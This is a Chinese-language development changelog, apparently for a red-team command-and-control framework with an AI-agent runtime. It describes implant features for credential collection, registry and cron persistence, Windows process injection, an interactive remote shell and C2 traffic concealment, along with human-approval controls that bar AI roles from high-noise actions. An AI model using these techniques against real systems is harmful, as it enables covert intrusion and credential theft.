    建议替代能力、人类驳回理由、EDR 拦截与租约抢占转为持久约束注入下一轮。
    检查点原子持久化（可跨重启恢复 PARKED 状态）、轨迹账本 JSONL 记录模型
    决策/票据/唤醒/审批卡/策略/Token/费用；`wait_for_events` 停车期间零模型
    调用；步数/Token/费用/连续无进展与重复结果循环检测触发自动挂起
    （`budget.steps_exhausted`、`no_progress.loop_detected` 等）。
  - 分层模型路由：fast/deep/local 三档 + 按角色默认路由、同 Agent 粘滞亲和、
    RPM 滑动窗口、错误自动降级备用端点；本地隐私锁定（`offline_analyst` 与
    `STRICT_LOCAL` 永不选中云端端点）；OpenAI 兼容 `/chat/completions`
    客户端（支持 tool_calls、usage 与费用核算）；`models/example-models.yaml`。
  - 测试：`internal/redact`、`internal/board`、`internal/mcp`、`internal/ai`
    单测覆盖映射/幻觉词元/注入边界、角色过滤、票据恢复、Resources、异步等待、
    SSE/HTTP、通知、检查点重启、预算/循环熔断、模型路由/故障转移/本地锁定；
    `TestM6MCPAndAgentRuntime` e2e 覆盖真实 mTLS AI 证书、MCP stdio 全链路、
    等待沉睡 2 秒 Beacon 的异步票据与事件唤醒、高噪能力 HITL 审批与驳回、
    RoE 硬拒、合成词元拒绝、stdio 服务端通知、agentd 对接模拟 LLM 的完整
    编排闭环、AI 归属任务与步数预算自动挂起。
- **M6 后续项**：更多模型供应商原生协议与 TPM 限流；持久化多 Agent 并发调度
  与 Playbook DAG 执行器；基于世界模型快照的离线回放评测界面；更细粒度
  置信度与语义脱敏（如自适应 Tier 4 文档分类）；MCP Streamable HTTP 会话
  头/断线续传与标准客户端兼容矩阵。

- **M7（硬化与实战前验收完成；长期外场情报与真实硬件 FIDO2 集成可继续演进）**：
  - 单张诊断视图：ControlService 新增 `GetDiagnostics`（operator 专用，AI 角色
    明确拒绝）与 `c2ctl diagnose --trace/--task/--session [--format md|json]`；
    聚合 sessions、tasks/transitions、leases、footprints、outbox events 与
    audit_ledger，按 control/transport/session、governance.hitl、governance.lease、
    governance.policy、implant.poll_window、implant.ack_loss、task.manual_check、
    analyzer.offline_parse、cleanup.footprints 等层输出结构化 findings 与
    `probable_layer`，可定位“卡在审批、租约、策略、传输/种植体、解析还是清理”。
  - 失陷处置 Runbook：`internal/runbook` 固化 Docs/31 五级场景（implant/edge/
    ai/operator/teamserver）；`c2ctl incident list/show/run` 可执行 L1–L4 吊销、
    任务取消失效、AI 租约人类抢占与 fencing 递增、包络冻结；L5 默认
    `--mode freeze` 调用可逆 `FreezeServer`（写审计、驱逐内存密钥并退出，保留
    `key_envelope.sealed`，重启输入口令可恢复）；仅 `--mode shred` 才不可逆。
  - 不可逆动作强化：`ShredEnvelope` 服务端强制 `confirm=true`、
    `confirmation_phrase=SHRED-ENVELOPE` 与 Ed25519 硬件密钥断言（Teamserver
    `--shred-pubkey` 固定离线公钥），验签通过后先写 `key.shred` 审计再覆写删除
    密钥头；`c2ctl pki cold-root --pub-out` 导出 PKIX 公钥；`c2ctl key shred`
    缺少任一确认都在本地与服务端双侧拒绝。
  - 进程/内存与供应链硬化：Teamserver/agentd/builder/analyzer/worker 启动时
    设置 `RLIMIT_CORE=0`（`internal/harden`，Linux），配合既有 mlock/MADV_DONTDUMP；
    `scripts/supply-chain-check.sh` 校验 `deps.lock`（go.mod/go.sum SHA-256）、
    `go mod verify`、无 `replace/exclude`、沙箱零外网接口与 fail-closed 测试、
    信封/memlock/预检回归；`deps.lock` 固化依赖清单哈希。
  - 混沌与压力验证：`internal/store/stress_test.go` 16×25 并发事务压测
    outbox+audit 并 `PRAGMA integrity_check`；`internal/sandbox` 验证隔离网络
    命名空间仅有 `lo` 无外部接口；`TestM7HardeningDiagnosticsChaosAndRunbooks`
    e2e 覆盖诊断 Markdown/JSON、HITL probable layer、8 路并发任务、暂停植入体
    后创建排队任务并硬杀/重启 Teamserver 恢复提交、五级 Runbook 列表、
    AI 证书吊销+租约抢占+任务 `CANCELLED_PREEMPTED`、可逆冷锁后口令恢复会话。
  - 交付文档：`Docs/M7失陷处置Runbook.md`、`Docs/M7授权项目启用检查单.md`。
- **M7 后续项**：FIDO2/WebAuthn 硬件令牌原生断言（当前为等价离线 Ed25519
  PEM 断言接口）；长周期多日无人值守 soak 与真实公网边缘混沌；全量内存
  forensic 自检；诊断视图进一步接入 Web 图形化时间线。
- **M8（实装化：并发运行时、能力包 v1/v2/M8-4 高噪声能力包、带内流式 Blob 与 OOB 自动交接，已完成）**：
  - 并发任务运行时：`implant/workhorse/runtime.go` 将能力执行从轮询循环中
    解耦——固定 worker 池（默认 4，`c2ctl build/enroll --max-concurrent`，
    配置项 `max_concurrent_tasks`）、有界队列（满则立即回执
    `INTERNAL: task queue full`，不阻塞心跳）、per-task 截止时间（取
    `TaskDispatch.deadline` 与 30 分钟硬上限）、运行中协作取消、重复派发去重、
    完成即唤醒轮询；任务运行期间 poll 循环持续心跳，并按 500ms 粒度收取控制帧。
  - 跨端纪律：排队/运行中任务收到 `CancelTask` 立即取消上下文并应答
    `TaskCancelled`（服务端收敛 `CANCELLED_ON_TARGET`）；已完成未回传的任务不
    回取消、结果照常发送（`COMPLETED_AFTER_CANCEL`）；`ProbeTaskState` 对
    排队/运行中任务返回 `RUNNING`；传输断开时中止在途任务，由服务端按投递
    语义探测/重派。`linux.cat` 的 FIFO 阻塞读与 BOF 原生调用采用看门狗方式，
    超时/取消时释放 worker（后台 goroutine 自行结束）。
  - 能力包 v1（Linux/Windows 双侧实现）：`linux.netstat`（TCP/UDP 连接与监听、
    PID/进程名；Linux `/proc/net/*` + `/proc/<pid>/fd` inode，Windows
    `GetExtendedTcpTable/GetExtendedUdpTable`）、`linux.users`（本地账户与
    管理员组；`/etc/passwd`+`/etc/group` / `NetUserEnum`+
    `NetLocalGroupGetMembers`）、`linux.env`、`linux.sysinfo`、`linux.hash`
    （流式 SHA-256）、`linux.exec`（按显式 argv 启动短进程，不经过 shell、
    非交互式，PTY 留给玻璃柜插件；stdout/stderr 各 1MiB 截断、退出码/耗时、
    `timeout_sec` 超时杀进程组；noise tier 3、AT_MOST_ONCE、
    `ai_allowed:false`，需人工审批或战术包络）。`c2ctl run --params-json`
    支持数组/数字参数，`c2ctl task get` 新增结果解码，Web 控制台补充
    `netstat/users/env/sysinfo/hash/exec` 命令与帮助。
  - 新增 `agent.proto` 增量结果消息（`NetstatResult`、`LocalUsersResult`、
    `EnvResult`、`SysInfoResult`、`FileHashResult`、`ExecResult`）。
  - M8-3 带内流式 Blob 与大结果分片：`wire.proto` 增量 `BlobInit`/`BlobInitAck`/
    `BlobFinalize`/`BlobFinalizeAck` 与 `BlobChunk.transfer_id/chunk_index`、
    `BlobAck.transfer_id/error`；Workhorse 超过 256 KiB 的任务结果不再内联进
    `TaskResult`，而是由 `implant/workhorse/blobout.go` 以 64 KiB
    `FRAME_TYPE_BLOB`（P3 最低优先级）分片上传——每轮 poll 先发 `BLOB_INIT`，
    再按服务端 `BlobAck.sack_bitmap` 只补发缺失分片（每 poll 最多 8 片），全部
    确认后发 `BLOB_FINALIZE`（root SHA-256）；服务端 `internal/blobxfer` 将分片
    `pwrite` 到 `blobs-staging/<transfer_id>.part`，SACK 位图驻留内存并仅每 4 MiB
    / 2s 或在状态变化时 checkpoint 到 `blob_transfers` 表（迁移 0011），
    `Finalize` 校验总大小与 SHA-256 后经 `task.Engine.HandleResults` 提交任务结果
    （>16 KiB 自动入内容寻址 Blob 库并写 `artifact.created`），并删除暂存文件；
    重连/重启后 `BLOB_INIT` 幂等返回当前位图续传。已在 Blob 库中的同内容 payload
    以 `sha256` 预检去重（`BlobInitAck.dedup_hit`，零分片、直接 finalize）。
    `executedRing` 增加 64 MiB 字节预算（溢出按最旧逐出并保留探测逐出窗口），
    传输完成/失败后释放 outbox 持有的 payload 引用；`c2ctl` gRPC 客户端将消息
    上限提升到 64 MiB 以便 `c2ctl artifact get` 取回大结果。仅算法侧为带内
    上行 `task_result`（M9 第四批已补 OOB 自动交接与失败回退；下行载荷、流式内存回调与每片独立压缩仍待后续）。
  - M8-4 高噪声能力包与治理矩阵（2026-12-29）：
    - 能力：`linux.token_enum`（当前进程令牌/身份/提权状态/特权与 Linux capabilities，
      只读）、`linux.cred_collect`（按路径有界采集凭据/秘密工件，返回类型提示、大小、
      SHA-256 与 base64 内容，默认 64 KiB、上限 512 KiB）、`linux.persist_install`
      （`mechanism=file|cron|run_key`：Linux 文件/cron 条目、Windows 文件或 HKCU/HKLM
      Run 注册表值；stateful，绑定清理配方）、`linux.persist_remove`（对应清理配方，
      幂等删除文件或注册表值）、`linux.inject`（Windows `VirtualAllocEx` +
      `WriteProcessMemory` + `VirtualProtectEx(RX)` + `CreateRemoteThread` 注入受限
      shellcode，等待线程退出并释放远端缓冲；Linux 返回 `supported:false`）。
    - 治理矩阵：上述能力全部 `noise_tier=3`、`AT_MOST_ONCE`、`ai_allowed:false`、
      `lease_mode=EXCLUSIVE_MUTATE`、`requires_clean_state=true`、配置 `EDRMatrix` 与
      output normalizer；变更类带 `cleanup_recipe_id`/`cleanup_param_map`（
      `persist_install` → `persist_remove`）。linter 新增严格门禁：任何
      `noise_tier>=3 && ai_allowed=false` 的能力必须具备排他租约、EDR 矩阵与
      clean-state 要求（`linux.exec` 同步补齐元数据）。默认策略下人工提交进入
      `PENDING_APPROVAL`（`opsec.noise.high_hitl`），审批或战术包络后入队；AI 角色
      一律命中 `opsec.ai.not_allowed` 硬拒绝；审批写入 `approval.*` 审计/outbox，
      成功后 `task.Engine` 自动登记 footprint，`persist_remove` 提交后核销为
      `VERIFIED_CLEANED` 并写 `footprint.cleaned` outbox。
    - 世界模型与 CLI：`cred_collect` 投影 SECRET `cred:<path>` 线索，`persist_install`
      投影 ARTIFACT `persistence_item`；`c2ctl task get` 将 `google.protobuf.Struct`
      结果按 JSON 缩进渲染。测试：`internal/capability` 矩阵/参数/严格 linter 单测、
      `internal/task` 审批/包络/AI 拒绝/清理闭环单测、`internal/worldmodel` 投影单测、
      `internal/policy` AI 拒绝回归、`implant/workhorse/caps_m8*` 与 Windows Run
      键/自注入单测；Linux e2e `TestM8HighNoiseCapabilityPack`。本机 Windows 真机
      冒烟通过：token_enum、cred_collect SHA-256、persist file 与 HKCU Run 键安装/
      删除并核销 footprint、向子进程注入 `xor eax,eax; ret` 得 exit_code 0。
  - 前端重构为 npm 构建的 React 工作台并补齐编辑/删除闭环：
    - 工程：`web/` 使用 Vite 7 + React 19 + TypeScript + Tailwind v4 + Zustand，
      `npm run build` 产出 hashed 资源到 `web/dist`（已入库），由 `web/embed.go`
      以 `//go:embed all:dist` 内嵌；`internal/server/web.go` 提供 `/ui/` SPA 服务
      （未知路由回退 `index.html`，缺失 `assets/*` 返回 404）与严格 CSP
      （`script-src 'self'`、`style-src 'self' 'unsafe-inline'`、`object-src 'none'`、
      `frame-ancestors 'none'`）。`make build` 依赖 `make web-build`；开发可用
      `cd web && VITE_API_TARGET=http://127.0.0.1:7446 npm run dev`。原零构建
      `web/public/{index.html,app.js,style.css}` 已整体删除。
    - 信息架构：顶栏（品牌、连接/事件流状态、服务器信息、VRF、命令面板、主题、
      退出）+ 窄图标导航（会话/监听器/载荷/基础设施/治理/事件/证据，带在线会话与
      待审批角标）+ 会话工作区（会话列表；控制台历史/Tab 补全/Ctrl+L/结构化结果
      卡片；文件面包屑、过滤/排序、预览/下载/哈希/上传/删除；任务筛选与任务详情
      抽屉；概览含租约卡片、快速侦察、最近任务与世界模型交互图谱）。
    - 通用对话框：确认/原因/租约、任务详情抽屉（每秒刷新、策略判定、状态时间线、
      取消/重跑/诊断/产物）、运行能力（模板、包络、`--force`）、诊断中心、命令
      面板（`Ctrl+K`）、文件预览（文本/十六进制）、SHA-256、服务器信息、边缘/证书
      凭据 PEM 下载。
    - 新增编辑/删除能力（proto 增量 + Go + Connect-JSON + Web API + `c2ctl`）：
      `UpdateListener`（改名称/URL/RoE CIDR；URL 变化先绑定新端口，成功后释放无引用
      旧端口；VRF 不可变）、`DeleteListener`（仍有未关闭会话或 ACTIVE 植入体时返回
      412 并级联删除 `listener_endpoints`/`shaping_profiles`，随后释放动态端口；
      `implantListenerManager.ReleaseURL`）、`UpdateEdgeNode`（已吊销节点不可改）、
      `DeleteShapingProfile` 与 `EdgeProfile.active`（`PublishShapingProfile`/
      `ListShapingProfiles` 返回启停状态，UI 支持启用/停用/删除）；Web 构建记录
      `PATCH/DELETE /api/web/builds/{buildId}`（改名/移除记录，保留 Blob、植入体与
      载荷血缘）；`c2ctl listener update/delete` 保持 CLI 对等。写审计
      `listener.create/update/delete`、`edge.update`、`profile.delete`、
      `payload.build.rename/delete`。
    - 监听器协议选择（2026-12-30）：`Listener.kind` 由上线 URL scheme 派生并
      落库，支持 `http`/`https`/`ws`/`wss`/`tcp`/`doh`/`dohs`/`doh+http`；
      `implantListenerManager` 为 `http`/`ws`/`doh+http` 绑定 HTTP 网关端口、
      为 `tcp` 动态绑定原始 TCP 载体（复用 `--implant-tcp-addr` 时共享基础端口），
      `https`/`wss`/`doh`/`dohs` 仅作对外地址由边缘网关或反向代理终结 TLS；
      `UpdateListener` 支持同 `host:port` 的 HTTP 家族↔TCP 协议切换（共享 HTTP
      socket 保持、跨传输先释放独占旧 socket 并失败回滚，被其他活动监听器共享时
      拒绝），删除/切换按绑定地址引用计数释放；`c2ctl listener create/update
      --protocol`（`--url` 可只写 `host:port`）；Web 监听器弹窗新增协议下拉
      （粘贴完整 URL 自动识别 scheme）、地址预览与 `prefer_oob` 勾选，列表新增
      协议/OOB 徽标；Web 载荷构建服务器地址覆盖与 OOB 默认基地址适配非 HTTP
      scheme（`ws`/`wss`/`doh+http` 等映射到 `/oob/`，`tcp` 跳过）。测试覆盖：
      `internal/server/listener_url_test.go`、`implant_listeners_test.go` 的动态
      WS/DoH/TCP 绑定与重启恢复、`control_listener_protocols_test.go` 的创建/列表/
      同地址协议切换，以及 `internal/oob/url_test.go`。
    - 世界模型治理与攻击路径工作台（2026-12-30）：增量 proto RPC
      `MergeEntities`/`SplitEntity`/`QueryAttackPaths`/`QueryUnexploredFrontier`
      （operator 全量、auditor 仅读路径/前沿、MCP/AI 角色默认拒绝；Connect-JSON
      全量映射）。`worldmodel.MergeEntitiesWithActor`/`SplitEntityWithActor`
      强制同 VRF（跨 VRF 直接拒绝）与源实体活跃校验，双实体 epoch 递增、边重挂、
      写 `world.entity_merge`/`world.entity_split` outbox 与 `world.entity.merge`/
      `world.entity.split` 审计（记录操作员与 reason），并通过 Teamserver 注入的
      `ApprovalInvalidator` 在同一事务内调用
      `task.InvalidatePendingApprovalsForEntityTx` 失效引用实体的
      `PENDING_APPROVAL` 任务/审批（`INVALIDATED`/`INVALIDATED_STALE`）。
      `internal/worldmodel/paths.go` 在活跃实体（排除已合并/拆分墓碑）上提供确定性
      OPSEC 加权 Top 路径（`1 + 诱骗分/20`，跳过诱骗 >80，默认 SESSION/IDENTITY →
      SECRET/特权 IDENTITY，1–8 跳/1–10 条）与低诱骗前沿列表（默认诱骗 ≤60）。
      CLI 新增 `c2ctl world merge/split/paths/frontier`；Web 拓扑页新增右侧「攻击
      路径规划」与「未探索前沿」面板（路径卡片、图谱高亮、可设起点/终点、隐藏
      已替代实体，SVG 画布支持路径边/节点高亮与墓碑虚线样式），实体检视新增
      「合并到…」「拆分为新实体…」对话框（目标选择、锚点/类型、原因、epoch 与
      失效审批结果反馈）。测试覆盖 `internal/worldmodel/{paths_test.go,
      governance_test.go}`、`internal/server/control_world_test.go`（路径/前沿、
      拆分与合并事务性审批失效、跨 VRF/项目范围/角色矩阵、Connect-JSON）。
    - Linux PTY「玻璃柜」插件（2026-12-30）：增量 wire/control 契约（
      `PivotOpen.protocol="pty"` + `PivotPtyResize`/`PivotOpenResult.pid,shell`、
      流式 `ControlService.Pty` 与 `PtyOpen/PtyData/PtyResize/PtyClose` 消息）；
      Workhorse 新增 `pty_linux.go`（`openpty`/`/dev/ptmx` + `Setsid/Setctty`
      启动真实交互 Shell，Windows/其他平台返回不支持）并复用 L3 PIVOT 信用流控、
      交互升档与 `ghost` 构建剥离；新增 `capability.LinuxPTYPlugin` 契约
      （noise tier 3、AT_MOST_ONCE、`AIAllowed:false`、`EXCLUSIVE_MUTATE`、
      EDRMatrix、RequiresCleanState、spawns_child_process/requires_interactive_boost）
      通过 `task.EvalRequest.CapabilityOverride` 走既有确定性策略/RoE/包络/诱骗
      评估，不注册为可派发任务能力；`openPty` 硬性要求人工操作者（AI/MCP/
      builder/analyzer mTLS 角色与 auditor 账户拒绝），高噪声默认
      `REQUIRE_HITL` 须显式 `--force`（人工 OPSEC 降级为 ALLOW_WITH_WARNING）
      或覆盖包络，RoE 硬拒绝不可覆盖；迁移 0022 为 `blobs` 增加
      `source_session_id`/`vrf_id` 供 PTY Asciicast 录像产物做项目隔离；
      PTY 流全程按 Asciicast v2 JSONL 录制（上限 8 MiB，超出截断）并在关闭时
      落盘为 `application/x-asciicast` artifact，写 `pty.open`/`pty.close` 审计
      与 `pty.opened`/`pty.closed` outbox；Web 新增 `/api/web/pty` WebSocket
      终端桥（`Sec-WebSocket-Protocol: cs-pty-v1` + `token.<token>` 子协议认证，
      浏览器二进制帧传 PTY 输入输出，JSON 文本帧传打开/关闭/resize），会话工作区
      新增「终端」页签（`TerminalTab.tsx` + xterm.js + fit addon，策略警告/
      强制确认/优雅关闭/终止保存/Asciicast 回放/产物台账入口）；CLI 新增
      `c2ctl pty <session_id> [--shell] [--force] [--envelope]`（Unix raw 终端、
      窗口尺寸同步；Windows Console VT 输入/输出）。`web/package.json` 新增
      `@xterm/xterm@5.5.0`、`@xterm/addon-fit@0.10.0`；`web/dist` 重建为
      `assets/index-CmdYDE3S.js` / `index-BcZ5yKPi.css`。测试：
      `internal/capability/pty_plugin_test.go`、`internal/pivot/pty_test.go`、
      `internal/server/pty_test.go`（Asciicast 截断/落盘/项目归属、人工策略与
      角色守卫、WebSocket 认证与策略拒绝）及 Linux e2e
      `TestM8PtyGlassCabinet`。
    - 测试：`internal/server/control_crud_test.go` 覆盖监听器/边缘节点/Profile
      CRUD（动态端口绑定与释放、共享 URL 引用计数、删除前置条件与级联、active
      往返、审计）；`webbuild_test.go` 覆盖构建记录 PATCH/DELETE 鉴权、校验与血缘
      保留；`implant_listeners_test.go` 覆盖 `ReleaseURL` 释放后可重绑；
      `web_assets_test.go` 断言新 SPA 入口、hashed 资源、CSP 与 SPA 回退；
      `tests/e2e/webui_test.go` 更新静态 UI 断言并增加上述 CRUD Connect/Web API
      流程与真实载荷构建/下载校验。
  - 前端工作台第二轮（纯前端，不改 proto/Go；`web/dist` 已重建）：
    - 布局：顶栏去噪并新增待审批/活动任务入口、控制台停靠开关；64px 导航轨 9 项
      （新增「态势」「任务」一级视图）；会话页会话树 200–420px 可拖拽/折叠；右侧全局
      检视抽屉（任务详情 / 实体检视，≥1280px 内联、<1280px 覆盖层）；底部多会话控制台
      停靠区（`Ctrl+反引号`，与页签共享 `consoleBySession` 输出）；`components/Splitter`
      指针/键盘/双击复位，`cs_layout_v1` 持久化布局（读取时 clamp）。
    - 寻址与快捷键：`router.ts` 无依赖 hash 路由（视图/页签/选中会话/`?inspect=`，
      刷新、深链、前进/后退还原；登录首批加载后应用初始 hash）；`Ctrl+K`/`Alt+1..9`/
      `Alt+↑/↓`/`Ctrl+B`/`Ctrl+J`/`Ctrl+反引号`/`?` 帮助浮层；命令面板与会话右键菜单新增
      “在底部控制台打开”。
    - 视图：全局任务台账（`loadTasks` 200 条、分类/会话/能力/搜索筛选、`VirtualList`
      固定行高窗口化、行内详情/取消）；态势视图（由原内嵌图谱抽为 `WorldGraphCanvas`，
      ResizeObserver 实测尺寸 + Fruchterman-Reingold 力导向 + 孤立实体外环排布 + 自动
      适配，搜索/类型过滤/定位当前会话/适配/重置，节点与实体检视联动）；会话概览改为
      世界模型摘要卡片（跳转态势视图/定位主机实体）。
    - SSE 与性能：事件按 `topic` 前缀 120ms 合并只触发对应 loader（`task.*→ListTasks`
      等，未识别 topic 才全量兜底），重连/轮询仍走 `refreshLive()`（不再含事件拉取）；
      事件缓冲 60ms 批量合并、最新在前、按 `seq` 去重、上限 500；`loadEvents` 从
      `lastEventSeq` 分段回填（200/页）；控制台每会话上限 500 行。
    - 页面骨架统一（`Page/PageHeader/PageBody/Toolbar/SearchInput`）覆盖监听器、载荷、
      基础设施、治理、事件、证据、任务、态势页；`web/package.json` 无新增依赖。
    - 验证：`npm run typecheck`、`npm run build`、`go test ./internal/server -run
      TestEmbeddedWebWorkbenchAssetsAndCSP`；本机 teamserver + Workhorse + 无头 Chrome
      CDP 共 51 项断言通过（深链/前进后退、分栏拖拽与持久化、检视内联与覆盖、停靠区、
      99 条任务虚拟滚动、SSE 仅触发 `ListTasks`、零 JS 异常），详见验收报告第 19 节。
  - 前端工作台第三轮：底部停靠区扩展为多类型标签（纯前端，`web/dist` 已重建）：
    - 标签模型统一为 `dockTabs`（`console:<sessionId>` 会话控制台 + `tasks` 任务台账 +
      `events` 事件流），`openDockPage/closeDockTab/setDockActive` 为新动作；会话控制台
      仍最多 8 个（仅逐出最旧控制台标签，页面标签固定）；`Ctrl+反引号`/顶栏按钮在停靠区
      已有标签时原样恢复上次活动标签，无标签时选中会话打开其控制台、否则打开任务台账。
    - 标签栏新增「+ 当前会话 / + 任务台账 / + 事件流」添加入口（已打开则不显示），任务
      标签带活动+需核查角标、事件流标签带状态点；空态提供「打开当前会话控制台 / 打开
      任务台账 / 打开事件流」；命令面板新增“在停靠区打开 · 任务台账/事件流”；停靠区
      分隔条与顶栏按钮改名“停靠区”。
    - 共享组件：任务台账抽为 `components/TaskLedger.tsx`、事件流抽为
      `components/EventStream.tsx`（`compact` 模式供停靠区：窄筛选、工具栏内刷新、
      事件卡片内部滚动）；`TasksView`/`EventsView` 退为页面外壳，独立页面行为不变；
      停靠区中已打开的页面标签保持挂载（`hidden` 切换），切标签不丢失筛选/搜索/展开状态。
    - 验证：`npm run typecheck`、`npm run build`、`go test ./internal/server -run
      TestEmbeddedWebWorkbenchAssetsAndCSP`；本机 teamserver + Workhorse + 无头 Chrome
      CDP 28 项断言通过（三类标签开合/切换、停靠区内筛选与 topic 过滤、切标签保留筛选与
      控制台输出、收起再展开保留标签、空态动作、命令面板入口、1100px 无横向溢出、零
      JS 异常），详见验收报告第 20 节。
  - 前端工作台第四轮：会话多标签与左右并排（纯前端，`web/dist` 已重建）：
    - 会话标签条（`components/SessionTabStrip.tsx`）：在会话列表点击会话即在顶部打开/
      激活标签（`sessionTabs`，活动标签 = `selectedSessionId`），每个会话独立记忆工作区
      子页签（`workspaceTabBySession`）；标签显示状态点/租约与关闭 ×，主机名重复时自动
      追加会话 ID 后 4 位；关闭活动标签回退到相邻标签，关闭最后一个回到空态；
      `loadSessions` 会裁剪已不存在的会话标签。
    - 并排视图：标签条右侧「并排」按钮（需 ≥2 个标签，无伙伴时提示）把工作区拆为
      `selectedSessionId`（主栏）与 `splitSessionId`（副栏）两栏（`SessionsView.tsx` 的
      `SplitPanes`：ResizeObserver + `Splitter`，比例 0.25–0.75 持久化到
      `cs_layout_v1.splitRatio`）；每栏是完整 `views/session/SessionWorkspace.tsx`
      （头部 + 控制台/文件/任务/概览）；点击伙伴标签、列表项或副栏「切为主视图」互换
      两栏并切回各自上次子页签，副栏 × 或「并排」关闭分屏；会话右键菜单、工作区“更多
      操作”菜单与命令面板新增“并排对照”。
    - 文件状态按会话隔离：`fileStates: Record<sessionId, FileState>` 取代单一
      `fileState`（`fileStateOf`/`patchFileState`），`browseFiles/previewRemoteFile/
      downloadRemoteFile/deleteRemoteFile/uploadFileToDir/hashRemoteFile` 均按
      sessionId 读写，并排两栏可同时浏览不同会话目录互不覆盖；移除 `FilesTab`/
      `ConsolePane` 中会重复的静态 DOM id（控制台输入保留 `data-testid="console-input"`）。
    - 深链与路由：`router.ts` 新增 `split` 查询参数（`#/sessions/<id>/<tab>?split=<id2>`，
      可与 `inspect=` 共存），刷新/前进后退/切换视图后还原标签、分屏与检视；
      `selectSession` 统一走 `openSessionTab`。
    - 验证：`npm run typecheck`、`npm run build`、`go test ./internal/server -run
      TestEmbeddedWebWorkbenchAssetsAndCSP`；本机 teamserver + 两个 Workhorse 植入体
      （两会话）+ 无头 Chrome CDP 共 46 项断言全部通过（标签打开/切换/去重后缀/关闭
      回退、并排开关与互换、两栏控制台输出隔离、子页签记忆、两栏文件浏览隔离、分屏
      拖拽与比例持久化、`?split=` 深链重载、右键/命令面板/更多菜单入口、`Alt+↓` 切会话、
      与检视抽屉/停靠区/快捷键/态势视图组合回归、1440 与 1100 无横向溢出、零 JS 异常）。
  - 测试：`runtime_test.go` 覆盖并发/唤醒/去重/取消四态/截止时间/队列满/中止
    重派/RUNNING 探针；平台解析单测与 Windows 冒烟；`blobout_test.go` 覆盖分片
    顺序/乱序位图补发/去重直通 finalize/断线重同步/失败与超时/有界保留；
    `internal/blobxfer` 覆盖乱序 SACK、重复分片、校验失败、断点续传（重建
    Service 走 checkpoint + staging）、去重、任务失效中止与参数校验；
    `internal/gateway` 覆盖 blob 控制帧与分片帧路由；`internal/transfer` 覆盖
    SACK 原始位图往返；Linux e2e `TestM8ConcurrentTasksKeepBeaconResponsive`、
    `TestM8CapabilityPackV1`、`TestM8LargeResultBlobStreaming`（600 KiB
    `linux.cat` 多片流式上传 → `artifact get` 校验内容 → 同内容二次任务去重），
    并更新 `TestM4CancelAfterDispatchConverges` 为运行中取消收敛
    `CANCELLED_ON_TARGET`。
- **M9（传输隐蔽：心跳工作窗口、会话密钥棘轮、服务端静态公钥双槽换代、多载体/塑形/长尾心跳/OOB 自动交接/睡眠内存保护，已完成）**：
  - 心跳策略与工作窗口：新共享包 `internal/hbpolicy`（语法
    `"<days> <HH:MM>-<HH:MM>[,<HH:MM>-<HH:MM>...] [<IANA TZ>]"`，支持 `*`、
    `Mon-Fri`、逗号多段、`24:00` 终点与 IANA 时区，拒绝跨午夜回绕；提供
    `Active`/`NextStart`/`OffWindowGap`/`ParseAndGap`/`ActiveElapsed` 与
    `Override.Effective`）。迁移 0012 给 `sessions` 增加
    `hb_sleep_sec/hb_jitter_pct/hb_work_window/hb_generation/key_epoch`；
    `sessions.sleep_sec/jitter_pct` 保持植入体上报值。新增 operator-only RPC
    `SetSessionHeartbeatPolicy`（`sleep_sec=0` 且 jitter/window 为空表示清除并
    递增 generation；写审计 `session.heartbeat_policy` 与同 topic outbox）；
    `SessionSummary` 追加 `heartbeat_policy=17`、`heartbeat_policy_generation=18`、
    `key_epoch=19`，`sleep_sec/jitter_pct` 返回生效值。网关在 poll 响应中按
    `hb_generation` 增量下发 `HeartbeatPolicy` 帧（清除时 `sleep_sec=0`），新
    transport 会重发当前策略；Workhorse 窗口外一次睡到下一个窗口开始、窗口内
    `sleep_sec ± jitter_pct`。`internal/lifecycle` 离线/失联收敛阈值改用有效心跳
    与 `hbpolicy.ActiveElapsed`（窗口外不计时），`task.Create` deadline 按
    `ParseAndGap` 顺延、`task.ProbeOverdue` 同样只累计窗口内活跃时长。
  - 会话密钥棘轮：每个 transport 持单调递增 `key_epoch`（默认 1）。handshake
    请求 `KeyEpoch`：0=首次/恢复后采用服务端当前代次，N=当前代次重连，
    N+1=重协商，其余返回 409；响应 `HandshakeMessage.KeyEpoch` 与之后所有
    `SealedEnvelope.KeyEpoch` 回带代次，代次不符的 poll 返回 409 `stale key
    epoch`。服务端 `--transport-rekey-age`（默认 6h）/`--transport-rekey-bytes`
    （默认 64 MiB）达到阈值后经 `KeyEpochNotice{key_epoch=epoch+1}` 通知一次；
    植入体侧 `--rekey-after-sec`/`--rekey-after-bytes`（`c2ctl build` 与
    `implant enroll`，默认 6h/64 MiB，写入 `provision.ImplantConfig`）可自触发。
    重协商用同一 Noise_IK 静态身份重新握手派生新 transport 密钥、递增并持久化
    epoch、立即替换同会话旧 transport；会话 ID 与排队任务不变，跳过重复
    `session.online` outbox 并审计 `session.rekey`。
  - 服务端静态公钥双槽换代（第二批）：新增 `internal/serverkey` 定义冷端签名的
    规范化消息（`cyberstrike.server-key-rotation.v1\nepoch=<N>\npublic_key=<base64>`）
    与 Ed25519 验签；`server_key.{json,sealed}` 从单密钥格式迁移为
    `current`/`previous`/`pending` 槽位（保留稳定的 `server_id`，旧文件读取时
    自动迁移并支持信封密封写入）。新增 operator-only RPC：`PrepareServerKeyRotation`
    生成并持久化 pending 下一 epoch 密钥（未签名不接受握手）、
    `ActivateServerKeyRotation` 用 `--cold-root-pubkey` 验证冷端签名后把 pending
    置为 current、旧 current 降为 previous 并记录退役时间宽限、
    `RetireServerKey`（无 `--force` 时须宽限期已过且无未关闭会话仍绑定旧代次；
    退役后清零并移除旧私钥，保留公开审计记录）、`GetServerKeyStatus`（槽位状态与
    当前/旧代次会话数）。Teamserver 新增 `--cold-root-pubkey`（PEM，验签并下发给
    新载荷）与 `--server-key-retire-grace`（默认 24h）；`GetServerInfo` 追加
    `cold_root_public_key=8`、`server_key_epoch=9`，`c2ctl build`/
    `c2ctl implant enroll`/BuildFactory/Web 构建把 `server_key_epoch` 与
    `cold_root_public_key` 写入 `provision.ImplantConfig`。网关握手按 current →
    previous 依次尝试 Noise_IK responder 并回带 `HandshakeMessage.server_key_epoch`，
    迁移 0013 为 `sessions` 增加 `server_key_epoch`；轮换激活后对仍使用旧静态公钥
    的 transport 在每次 poll 的 P0 帧重复下发带签名的 `ServerKeyUpdate`（幂等且
    可承受响应丢失），Workhorse 用内置冷端公钥验签后切换 `peerStatic` 并触发一次
    transport rekey（新静态密钥握手、保留同一会话与排队任务、跳过重复
    `session.online`）；未升级的旧公钥植入体在宽限期仍可上线，退役后握手 401。
